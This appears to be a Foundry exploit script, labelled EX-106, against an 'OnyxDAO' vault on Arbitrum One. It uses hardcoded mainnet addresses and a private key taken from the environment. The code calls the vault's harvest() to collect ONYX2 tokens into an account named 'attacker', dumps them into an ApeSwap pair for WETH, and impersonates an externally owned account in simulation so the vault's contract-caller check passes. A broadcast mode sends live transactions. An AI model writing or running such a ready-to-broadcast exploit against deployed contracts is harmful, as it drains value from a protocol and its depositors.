// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console2} from "forge-std/Script.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}
interface IOnyxVault {
    function harvest() external;
    function paused() external view returns (bool);
}
interface IApePair {
    function token0() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

/// EX-106 OnyxDAO prelaunch OnyxVault2 harvest -> ApeSwap ONYX2/WETH sale.
/// Chain: Arbitrum One (42161). Reads PRIVATE_KEY from env only. Default mode is simulation.
contract Execute is Script {
    address constant ONYX2 = 0x8605B705159646d86c003e8Ebb171ef91b9b0B9B;
    address constant VAULT2 = 0xAdF5863c964e78cebe93c201179923Bc957317dd;
    address constant PAIR = 0x4d3fa63b65A3d2C38Ac1606718E55F7819ea0E2A;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;

    function run() external {
        bool confirmed = keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) == keccak256("YES");
        bool dry = keccak256(bytes(vm.envOr("DRY_RUN", string("")))) == keccak256("1");
        require(confirmed || dry, "ABORT: set DRY_RUN=1 for simulation or CONFIRM_BROADCAST=YES for broadcast");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        require(!IOnyxVault(VAULT2).paused(), "ABORT: vault paused");
        require(IERC20(ONYX2).balanceOf(PAIR) > 0 && IERC20(WETH).balanceOf(PAIR) > 0, "ABORT: no pair liquidity");

        if (dry) {
            // LOCAL SIMULATION ONLY: prank as the EOA so OnyxVault2.notContract (msg.sender == tx.origin, no code) passes.
            vm.startPrank(attacker, attacker);
        } else {
            vm.startBroadcast(pk);
        }
        uint256 balBefore = IERC20(ONYX2).balanceOf(attacker);
        IOnyxVault(VAULT2).harvest();
        uint256 gained = IERC20(ONYX2).balanceOf(attacker) - balBefore;
        require(gained > 0, "ABORT: zero harvest callFee");
        require(IERC20(ONYX2).transfer(PAIR, gained), "transfer failed");

        (uint112 r0, uint112 r1,) = IApePair(PAIR).getReserves();
        address t0 = IApePair(PAIR).token0();
        (uint256 rW, uint256 rO) = t0 == WETH ? (uint256(r0), uint256(r1)) : (uint256(r1), uint256(r0));
        uint256 out = (rW * gained * 997) / (rO * 1000 + gained * 997);
        require(out > 0, "ABORT: zero WETH out");
        if (t0 == WETH) IApePair(PAIR).swap(out, 0, attacker, "");
        else IApePair(PAIR).swap(0, out, attacker, "");
        if (dry) vm.stopPrank(); else vm.stopBroadcast();

        console2.log("ONYX2 harvest callFee (wei)", gained);
        console2.log("WETH out (wei)", out);
        console2.log("recipient", attacker);
        console2.log("mode", dry ? "DRY_RUN_LOCAL_SIMULATION" : "BROADCAST");
    }
}
